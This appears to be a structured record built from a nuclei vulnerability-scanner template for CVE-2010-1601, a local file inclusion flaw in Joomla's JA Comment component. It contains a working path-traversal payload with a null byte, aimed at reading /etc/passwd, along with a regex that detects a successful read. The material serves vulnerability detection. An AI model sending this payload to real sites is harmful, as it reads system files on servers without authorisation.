# Slot: fea6fce14fa8b5f0
## Domain
security/nuclei/medium

## Invariant
Joomla! Component JA Comment - Local File Inclusion

## Context
tags: cve, cve2010, joomla, lfi, edb, packetstorm, joomlamart, vuln
cwe: CWE-22
provenance: nuclei-templates/http/cves/2010/CVE-2010-1601.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/index.php?option=com_jacomment&view=../../../../../../../../../../etc/passwd%00']

## Gate
- regex part=body values=['root:.*:0:0:'] cond=or
- status part=body values=[200] cond=or

## Embedding
6fL9/CTw/wUG8wYBCwcNBPoIAgP9ARby9AHz7wHNDgAE/fwL+fb0BwEA+f3u6Q0OCAUO7/v7C/8KGPUFAA7JFAgK9PfwA+0MBB4JCgQQ+wDsA/30BwgEHAkA9ekk/ugJBv3rf+L+AO8MAgj2BvsE/f7mBuUIAfz/E/0P9xEB/g0TFvUW//X4CPb+Egj79e71/g3uC//1+R/rHQMB9gnuCwjnCibz4e4MFu76EP/o/QEGJgQQAAH0DfX69fD1B9/6/gEW/AHyDNo1E/0U3v0F9ff45wMPC+QE6BImA/EB7ZMCCgH77QsC9gYZBPXj8QUP+OsKAvnnAg0CNg8B5g0ZAOUC8PYcCR8FCAbkAfEN9An17wX7Fhb2Afj5BhIKCesBBRIEFgHyJgP1AQn3AAQIFgASB/QM7uwS//ny8fsMAKb8GgD4CQbi6BD9CPrz+AwGFh7u/wlGFPkM+Qj++/0JDggL/fUABv3uE+n//Or59//yFgMI/A8JBvHv/QjxDRPm

## Metadata
- source: marked
- severity: medium
